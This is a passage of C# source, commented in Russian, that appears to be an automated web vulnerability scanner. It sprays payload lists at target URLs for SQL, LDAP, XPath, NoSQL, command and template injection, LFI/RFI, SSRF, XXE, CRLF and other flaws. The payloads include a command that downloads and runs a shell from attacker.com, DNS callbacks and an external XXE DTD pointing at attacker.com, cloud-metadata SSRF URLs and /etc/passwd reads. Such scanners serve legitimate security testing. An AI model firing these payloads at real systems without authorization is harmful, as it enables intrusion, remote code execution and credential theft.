                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var startTime = DateTime.Now;
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                await _httpClient.GetAsync(testUrl, token);
                                var endTime = DateTime.Now;
                                
                                if ((endTime - startTime).TotalSeconds >= 1.5)
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "Blind SQL Injection",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "Critical",
                                        Description = "Time-based Blind SQL инъекция",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== LFI СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanLFI(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "../../../etc/passwd",
                "..\\..\\..\\windows\\win.ini",
                "../../../../etc/passwd",
                "....//....//....//etc/passwd",
                "%2e%2e%2fetc%2fpasswd",
                "%252e%252e%252fetc%252fpasswd",
                "..;/etc/passwd",
                "../../../../../../../../../../etc/passwd",
                "../../../../../../../../../../windows/win.ini",
                "php://filter/convert.base64-encode/resource=index.php",
                "php://filter/read=string.rot13/resource=index.php",
                "file:///etc/passwd",
                "file:///c:/windows/win.ini",
                "file:///etc/passwd%00",
                "../../../etc/passwd%00",
                ".././.././../etc/passwd",
                "....//....//....//etc/passwd"
            };

            var indicators = new[] { "root:x:", "[fonts]", "<?php", "bin/bash", "localhost", "127.0.0.1" };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "file", "path", "document", "folder", "root", "pg", "style", "pdf", "template", "include", "page", "inc" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                foreach (var indicator in indicators)
                                {
                                    if (content.Contains(indicator))
                                    {
                                        var vuln = new Vulnerability
                                        {
                                            Type = "LFI",
                                            Url = page,
                                            Parameter = param,
                                            Severity = "High",
                                            Description = $"Чтение файлов: {indicator}",
                                            Payload = payload
                                        };
                                        
                                        lock (lockObj)
                                        {
                                            vulns.Add(vuln);
                                            OnVulnFound?.Invoke(vuln);
                                        }
                                        return;
                                    }
                                }

                                if (IsBase64String(content.Trim()))
                                {
                                    try
                                    {
                                        var decoded = Encoding.UTF8.GetString(Convert.FromBase64String(content.Trim()));
                                        if (decoded.Contains("<?php") || decoded.Contains("root:x:"))
                                        {
                                            var vuln = new Vulnerability
                                            {
                                                Type = "LFI with PHP Filter",
                                                Url = page,
                                                Parameter = param,
                                                Severity = "High",
                                                Description = "PHP filter LFI - base64 encoded",
                                                Payload = payload
                                            };
                                            
                                            lock (lockObj)
                                            {
                                                vulns.Add(vuln);
                                                OnVulnFound?.Invoke(vuln);
                                            }
                                        }
                                    }
                                    catch { }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== RFI СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanRFI(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "http://evil.com/shell.txt?",
                "http://169.254.169.254/latest/meta-data/",
                "https://raw.githubusercontent.com/backdoor/shell.php",
                "data:text/plain,<?php phpinfo(); ?>",
                "ftp://attacker.com/shell.php",
                "\\\\attacker.com\\share\\shell.php",
                "http://localhost:8080/shell.php",
                "http://127.0.0.1/shell.txt"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "include", "page", "doc", "file", "url", "view", "content", "document" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                if (content.Contains("phpinfo()") || content.Contains("<?php") || content.Contains("ami-id"))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "RFI",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "Critical",
                                        Description = "Remote File Inclusion",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== SSRF СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanSSRF(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "http://169.254.169.254/latest/meta-data/",
                "http://169.254.169.254/latest/user-data/",
                "http://metadata.google.internal/",
                "http://127.0.0.1:8080/admin",
                "http://127.0.0.1:3306",
                "http://localhost:80",
                "http://[::1]:80",
                "file:///etc/passwd",
                "gopher://localhost:8080/_GET / HTTP/1.0",
                "dict://localhost:11211/",
                "ftp://ftp.attacker.com/",
                "http://attacker.com:53"
            };

            var indicators = new[] 
            { 
                "ami-id", "instance-id", "public-keys", "security-credentials",
                "root:", "mysql", "MongoDB", "password", "admin"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "url", "uri", "path", "dest", "redirect", "return", "out", "view", "dir", "show", "file", "document", "folder", "root" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                foreach (var indicator in indicators)
                                {
                                    if (content.Contains(indicator, StringComparison.OrdinalIgnoreCase))
                                    {
                                        var vuln = new Vulnerability
                                        {
                                            Type = "SSRF",
                                            Url = page,
                                            Parameter = param,
                                            Severity = "High",
                                            Description = $"Доступ к внутренним ресурсам: {indicator}",
                                            Payload = payload
                                        };
                                        
                                        lock (lockObj)
                                        {
                                            vulns.Add(vuln);
                                            OnVulnFound?.Invoke(vuln);
                                        }
                                        return;
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== XXE СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanXXE(List<string> pages, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                @"<?xml version=""1.0""?>
<!DOCTYPE root [
<!ENTITY test SYSTEM ""file:///etc/passwd"">
]>
<root>&test;</root>",
                
                @"<?xml version=""1.0""?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM ""http://attacker.com/xxe.dtd"">
%remote;
]>
<root/>",
                
                @"<?xml version=""1.0""?>
<!DOCTYPE foo [
<!ELEMENT foo ANY>
<!ENTITY xxe SYSTEM ""php://filter/read=convert.base64-encode/resource=index.php"">
]>
<foo>&xxe;</foo>",
                
                @"<?xml version=""1.0""?>
<!DOCTYPE foo [
<!ELEMENT foo ANY>
<!ENTITY xxe SYSTEM ""expect://id"">
]>
<foo>&xxe;</foo>"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages.Where(p => p.Contains(".xml") || p.Contains("xml") || p.Contains("soap")))
            {
                foreach (var payload in payloads)
                {
                    if (token.IsCancellationRequested) break;
                    
                    tasks.Add(Task.Run(async () =>
                    {
                        try
                        {
                            var content = new StringContent(payload, Encoding.UTF8, "application/xml");
                            var response = await _httpClient.PostAsync(page, content, token);
                            var responseContent = await response.Content.ReadAsStringAsync();

                            if (responseContent.Contains("root:x:") || 
                                responseContent.Contains("UID=") ||
                                responseContent.Contains("Failed to open"))
                            {
                                var vuln = new Vulnerability
                                {
                                    Type = "XXE",
                                    Url = page,
                                    Parameter = "XML Body",
                                    Severity = "High",
                                    Description = "XXE атака",
                                    Payload = payload
                                };
                                
                                lock (lockObj)
                                {
                                    vulns.Add(vuln);
                                    OnVulnFound?.Invoke(vuln);
                                }
                            }
                        }
                        catch { }
                    }, token));
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== COMMAND INJECTION СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanCommandInjection(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "; ls -la",
                "| dir",
                "&& whoami",
                "|| id",
                "`cat /etc/passwd`",
                "$(cat /etc/passwd)",
                "| ping -c 10 127.0.0.1",
                "; sleep 5",
                "| timeout 5",
                "& nslookup attacker.com",
                "| nslookup attacker.com",
                "`nslookup attacker.com`",
                "$(nslookup attacker.com)",
                "| wget http://attacker.com/shell -O /tmp/shell && chmod +x /tmp/shell && /tmp/shell"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "cmd", "command", "exec", "run", "ping", "traceroute", "nslookup", "dig", "host", "system" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var startTime = DateTime.Now;
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();
                                var endTime = DateTime.Now;

                                if (content.Contains("root:") || 
                                    content.Contains("uid=") ||
                                    content.Contains("DRIVE") ||
                                    content.Contains("Microsoft") ||
                                    content.Contains("command not found") == false && payload.Contains("ls") && content.Contains("bin"))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "Command Injection",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "Critical",
                                        Description = "Выполнение системных команд",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                    return;
                                }

                                if ((endTime - startTime).TotalSeconds > 4 && payload.Contains("sleep"))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "Command Injection (Time Based)",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "Critical",
                                        Description = "Time-based command injection",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== OPEN REDIRECT СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanOpenRedirect(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "//google.com",
                "https://google.com",
                "//evil.com",
                "////google.com",
                "https://evil.com",
                "\\/\\/google.com",
                "https:google.com",
                "javascript:alert(1)",
                "data:text/html,<script>alert(1)</script>",
                "%68%74%74%70%73%3a%2f%2f%67%6f%6f%67%6c%65%2e%63%6f%6d"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "redirect", "url", "next", "return", "dest", "out", "view", "dir", "show", "file", "document", "folder" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                
                                if (response.StatusCode == HttpStatusCode.Redirect || 
                                    response.StatusCode == HttpStatusCode.Moved ||
                                    response.StatusCode == HttpStatusCode.RedirectKeepVerb ||
                                    response.StatusCode == HttpStatusCode.RedirectMethod)
                                {
                                    var location = response.Headers.Location?.ToString();
                                    if (location != null && (location.Contains("google.com") || location.Contains("evil.com")))
                                    {
                                        var vuln = new Vulnerability
                                        {
                                            Type = "Open Redirect",
                                            Url = page,
                                            Parameter = param,
                                            Severity = "Medium",
                                            Description = $"Редирект на: {location}",
                                            Payload = payload
                                        };
                                        
                                        lock (lockObj)
                                        {
                                            vulns.Add(vuln);
                                            OnVulnFound?.Invoke(vuln);
                                        }
                                        return;
                                    }
                                }
                                
                                var content = await response.Content.ReadAsStringAsync();
                                if (content.Contains("window.location") && content.Contains("google.com"))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "Open Redirect (JavaScript)",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "Medium",
                                        Description = "JavaScript-based redirect",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== PATH TRAVERSAL СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanPathTraversal(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "../../../etc/passwd",
                "..\\..\\..\\windows\\win.ini",
                "../../../../etc/passwd",
                "....//....//....//etc/passwd",
                "%2e%2e%2fetc%2fpasswd",
                "%252e%252e%252fetc%252fpasswd",
                "..;/etc/passwd",
                "..\\..\\..\\..\\..\\boot.ini",
                "..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
                "file:///etc/passwd",
                "file:///c:/windows/win.ini"
            };

            var indicators = new[] { "root:x:", "[fonts]", "127.0.0.1", "localhost" };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "file", "path", "document", "folder", "root", "pg", "style", "pdf", "template", "include", "page", "inc" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                foreach (var indicator in indicators)
                                {
                                    if (content.Contains(indicator))
                                    {
                                        var vuln = new Vulnerability
                                        {
                                            Type = "Path Traversal",
                                            Url = page,
                                            Parameter = param,
                                            Severity = "High",
                                            Description = $"Чтение файлов: {indicator}",
                                            Payload = payload
                                        };
                                        
                                        lock (lockObj)
                                        {
                                            vulns.Add(vuln);
                                            OnVulnFound?.Invoke(vuln);
                                        }
                                        return;
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== CORS СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanCORS(string baseUrl, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            
            try
            {
                var request = new HttpRequestMessage(HttpMethod.Get, baseUrl);
                request.Headers.Add("Origin", "https://evil.com");
                
                var response = await _httpClient.SendAsync(request, token);
                
                if (response.Headers.Contains("Access-Control-Allow-Origin"))
                {
                    var cors = response.Headers.GetValues("Access-Control-Allow-Origin").FirstOrDefault();
                    
                    if (cors == "*")
                    {
                        vulns.Add(new Vulnerability
                        {
                            Type = "CORS Misconfiguration",
                            Url = baseUrl,
                            Parameter = "CORS Headers",
                            Severity = "Medium",
                            Description = "Access-Control-Allow-Origin: * - любой сайт может читать данные",
                            Payload = "Wildcard CORS"
                        });
                        OnVulnFound?.Invoke(vulns.Last());
                    }
                    else if (cors == "https://evil.com")
                    {
                        vulns.Add(new Vulnerability
                        {
                            Type = "CORS Misconfiguration",
                            Url = baseUrl,
                            Parameter = "CORS Headers",
                            Severity = "High",
                            Description = "Origin отражается в ACAO - уязвимость для атак",
                            Payload = "Reflected CORS"
                        });
                        OnVulnFound?.Invoke(vulns.Last());
                    }
                    
                    if (response.Headers.Contains("Access-Control-Allow-Credentials") &&
                        response.Headers.GetValues("Access-Control-Allow-Credentials").FirstOrDefault() == "true")
                    {
                        vulns.Add(new Vulnerability
                        {
                            Type = "CORS with Credentials",
                            Url = baseUrl,
                            Parameter = "Credentials",
                            Severity = "High",
                            Description = "Access-Control-Allow-Credentials: true - возможна кража данных",
                            Payload = "Credentials allowed"
                        });
                        OnVulnFound?.Invoke(vulns.Last());
                    }
                }
            }
            catch { }
            
            return vulns;
        }

        // ==================== CSRF СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanCSRF(List<string> pages, List<FormInfo> forms, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var tasks = new List<Task>();
            var lockObj = new object();
            
            foreach (var page in pages)
            {
                tasks.Add(Task.Run(async () =>
                {
                    try
                    {
                        var html = await _httpClient.GetStringAsync(page);
                        
                        // Ищем формы без CSRF токенов
                        var formMatches = Regex.Matches(html, @"<form.*?</form>", RegexOptions.Singleline | RegexOptions.IgnoreCase);
                        
                        foreach (Match form in formMatches)
                        {
                            if (!form.Value.Contains("csrf") && 
                                !form.Value.Contains("token") && 
                                !form.Value.Contains("authenticity_token") &&
                                (form.Value.Contains("method=\"post\"") || form.Value.Contains("method='post'")))
                            {
                                var vuln = new Vulnerability
                                {
                                    Type = "CSRF",
                                    Url = page,
                                    Parameter = "Form",
                                    Severity = "Medium",
                                    Description = "Форма без CSRF токена",
                                    Payload = "POST form without CSRF protection"
                                };
                                
                                lock (lockObj)
                                {
                                    vulns.Add(vuln);
                                    OnVulnFound?.Invoke(vuln);
                                }
                            }
                        }
                    }
                    catch { }
                }, token));
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== LDAP СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanLDAP(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "*",
                "*)(&",
                "*)(uid=*",
                "*)(|(uid=*",
                "admin*",
                "admin*)((|userPassword=*)",
                "*)(uid=*))(|(uid=*",
                "*)(|(cn=*",
                "*)(cn=*))(|(cn=*"
            };

            var errorPatterns = new[]
            {
                "javax.naming",
                "LDAPException",
                "com.sun.jndi",
                "SearchResult",
                "LDAPSearchException",
                "Invalid DN syntax"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "user", "username", "name", "cn", "uid", "samaccountname" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                foreach (var error in errorPatterns)
                                {
                                    if (content.Contains(error))
                                    {
                                        var vuln = new Vulnerability
                                        {
                                            Type = "LDAP Injection",
                                            Url = page,
                                            Parameter = param,
                                            Severity = "High",
                                            Description = $"LDAP ошибка: {error}",
                                            Payload = payload
                                        };
                                        
                                        lock (lockObj)
                                        {
                                            vulns.Add(vuln);
                                            OnVulnFound?.Invoke(vuln);
                                        }
                                        return;
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== XPATH СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanXPath(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "' or '1'='1",
                "' or ''='",
                "'] | //* | //*[",
                "' or 1=1 or '1'='1",
                "' or 1=1 and ''='",
                "admin' or '1'='1",
                "admin' or '1'='1' and password='1",
                "' and count(/*)=1 and '1'='1",
                "' and count(/*)=2 and '1'='1"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "user", "username", "name", "id", "q", "query" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                if (content.Contains("Welcome") || content.Contains("admin") || content.Contains("Success"))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "XPath Injection",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "High",
                                        Description = "XPath инъекция",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                    return;
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== NoSQL СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanNoSQL(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "{'$ne': ''}",
                "{'$gt': ''}",
                "{'$regex': '.*'}",
                "{\"$ne\": null}",
                "{\"$or\": []}",
                "{\"$where\": \"1==1\"}",
                "'; return true; var foo='",
                "'; return 'a'=='a' && ''=='",
                "\" || \"1\"==\"1",
                "\" || \"1\"==\"1\" && \"\"==\""
            };

            var errorPatterns = new[]
            {
                "MongoError",
                "MongoDB",
                "Uncaught MongoDB",
                "Cannot read property",
                "is not iterable"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "user", "username", "name", "id", "q", "query", "data", "json" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                foreach (var error in errorPatterns)
                                {
                                    if (content.Contains(error))
                                    {
                                        var vuln = new Vulnerability
                                        {
                                            Type = "NoSQL Injection",
                                            Url = page,
                                            Parameter = param,
                                            Severity = "High",
                                            Description = $"NoSQL ошибка: {error}",
                                            Payload = payload
                                        };
                                        
                                        lock (lockObj)
                                        {
                                            vulns.Add(vuln);
                                            OnVulnFound?.Invoke(vuln);
                                        }
                                        return;
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== SSTI СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanSSTI(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "{{7*7}}",
                "${7*7}",
                "{{7*'7'}}",
                "<%= 7*7 %>",
                "${{7*7}}",
                "{{7*7}}",
                "{{7*'7'}}",
                "{{7*7}}",
                "${7*7}",
                "${{7*7}}",
                "#{7*7}",
                "*{7*7}"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "name", "user", "username", "id", "q", "query", "template", "view" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                var content = await response.Content.ReadAsStringAsync();

                                if (content.Contains("49") || content.Contains("7777777"))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "SSTI",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "Critical",
                                        Description = "Server-Side Template Injection",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                    return;
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== CRLF СКАНЕР ====================
        private async Task<List<Vulnerability>> ScanCRLF(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var payloads = new[]
            {
                "%0d%0a",
                "%0a",
                "%0d",
                "\r\n",
                "\n",
                "\r",
                "%0d%0aLocation:%20http://evil.com",
                "%0d%0aSet-Cookie:%20Hacked=1"
            };

            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                var parameters = new[] { "redirect", "url", "next", "return", "dest", "out" };
                
                foreach (var param in parameters)
                {
                    foreach (var payload in payloads)
                    {
                        if (token.IsCancellationRequested) break;
                        
                        tasks.Add(Task.Run(async () =>
                        {
                            try
                            {
                                var testUrl = page.Contains("?") 
                                    ? page + "&" + param + "=" + Uri.EscapeDataString(payload)
                                    : page + "?" + param + "=" + Uri.EscapeDataString(payload);
                                
                                var response = await _httpClient.GetAsync(testUrl, token);
                                
                                if (response.Headers.Contains("Location") || 
                                    response.Headers.Contains("Set-Cookie") ||
                                    response.Headers.Contains("X-Hacked"))
                                {
                                    var vuln = new Vulnerability
                                    {
                                        Type = "CRLF Injection",
                                        Url = page,
                                        Parameter = param,
                                        Severity = "High",
                                        Description = "CRLF инъекция - возможен HTTP Response Splitting",
                                        Payload = payload
                                    };
                                    
                                    lock (lockObj)
                                    {
                                        vulns.Add(vuln);
                                        OnVulnFound?.Invoke(vuln);
                                    }
                                }
                            }
                            catch { }
                        }, token));
                    }
                }
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        // ==================== BLIND СКАНЕРЫ ====================
        private async Task<List<Vulnerability>> ScanBlindLDAP(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                tasks.Add(Task.Run(async () =>
                {
                    var startTime = DateTime.Now;
                    try
                    {
                        var testUrl = page + "?user=*)(uid=*))(|(uid=*";
                        await _httpClient.GetAsync(testUrl, token);
                        var endTime = DateTime.Now;
                        
                        if ((endTime - startTime).TotalSeconds > 2)
                        {
                            var vuln = new Vulnerability
                            {
                                Type = "Blind LDAP",
                                Url = page,
                                Parameter = "user",
                                Severity = "High",
                                Description = "Time-based Blind LDAP инъекция",
                                Payload = "*)(uid=*))(|(uid=*"
                            };
                            
                            lock (lockObj)
                            {
                                vulns.Add(vuln);
                                OnVulnFound?.Invoke(vuln);
                            }
                        }
                    }
                    catch { }
                }, token));
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        private async Task<List<Vulnerability>> ScanBlindXPath(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                tasks.Add(Task.Run(async () =>
                {
                    var startTime = DateTime.Now;
                    try
                    {
                        var testUrl = page + "?user=' and count(/*)=1 and '1'='1";
                        await _httpClient.GetAsync(testUrl, token);
                        var endTime = DateTime.Now;
                        
                        if ((endTime - startTime).TotalSeconds > 2)
                        {
                            var vuln = new Vulnerability
                            {
                                Type = "Blind XPath",
                                Url = page,
                                Parameter = "user",
                                Severity = "High",
                                Description = "Time-based Blind XPath инъекция",
                                Payload = "' and count(/*)=1 and '1'='1"
                            };
                            
                            lock (lockObj)
                            {
                                vulns.Add(vuln);
                                OnVulnFound?.Invoke(vuln);
                            }
                        }
                    }
                    catch { }
                }, token));
            }

            await Task.WhenAll(tasks);
            return vulns;
        }

        private async Task<List<Vulnerability>> ScanBlindNoSQL(List<string> pages, List<string> hiddenParams, CancellationToken token)
        {
            var vulns = new List<Vulnerability>();
            var tasks = new List<Task>();
            var lockObj = new object();

            foreach (var page in pages)
            {
                tasks.Add(Task.Run(async () =>
                {
                    var startTime = DateTime.Now;
                    try
                    {
                        var testUrl = page + "?user={\"$where\":\"sleep(2000)\"}";
                        await _httpClient.GetAsync(testUrl, token);
                        var endTime = DateTime.Now;
                        
                        if ((endTime - startTime).TotalSeconds > 1.5)
                        {
                            var vuln = new Vulnerability
                            {
                                Type = "Blind NoSQL",
                                Url = page,
                                Parameter = "user",
                                Severity = "High",
